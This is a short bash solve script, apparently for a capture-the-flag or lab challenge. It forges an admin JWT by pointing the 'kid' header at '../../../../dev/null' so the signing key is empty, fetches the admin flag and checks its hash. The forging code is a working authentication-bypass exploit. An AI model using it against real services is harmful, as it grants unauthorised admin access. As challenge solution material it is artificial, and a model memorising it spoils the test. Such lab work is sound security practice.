#!/usr/bin/env bash
set -euo pipefail

BASE_URL="http://${TARGET_HOST}:${TARGET_PORT}"

# Step 1: obtain a normal guest token to inspect the JWT header shape
curl -sS -X POST "${BASE_URL}/api/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"guest","password":"guest123"}' \
  | python3 -c "import json,sys; json.load(sys.stdin)['token']"

# Step 2: forge an admin token whose kid traverses to /dev/null, making the HMAC key empty
ADMIN_TOKEN=$(python3 - <<'PY'
import base64, hashlib, hmac, json

def b64(obj):
    return base64.urlsafe_b64encode(json.dumps(obj, separators=(',', ':')).encode()).rstrip(b'=').decode()

header = {"alg": "HS256", "typ": "JWT", "kid": "../../../../dev/null"}
payload = {"sub": 1, "username": "admin", "role": "admin"}
signing_input = f"{b64(header)}.{b64(payload)}"
sig = base64.urlsafe_b64encode(hmac.new(b"", signing_input.encode(), hashlib.sha256).digest()).rstrip(b'=').decode()
print(f"{signing_input}.{sig}")
PY
)

# Step 3: call the admin endpoint with the forged token
FLAG=$(curl -sS -H "Authorization: Bearer ${ADMIN_TOKEN}" "${BASE_URL}/api/admin/flag" \
  | python3 -c "import json,sys; print(json.load(sys.stdin)['flag'].strip())")

ACTUAL_HASH=$(printf '%s' "${FLAG}" | sha256sum | awk '{print $1}')
if [[ "${ACTUAL_HASH}" != "${EXPECTED_FLAG_SHA256}" ]]; then
  echo "Flag hash mismatch" >&2
  exit 1
fi
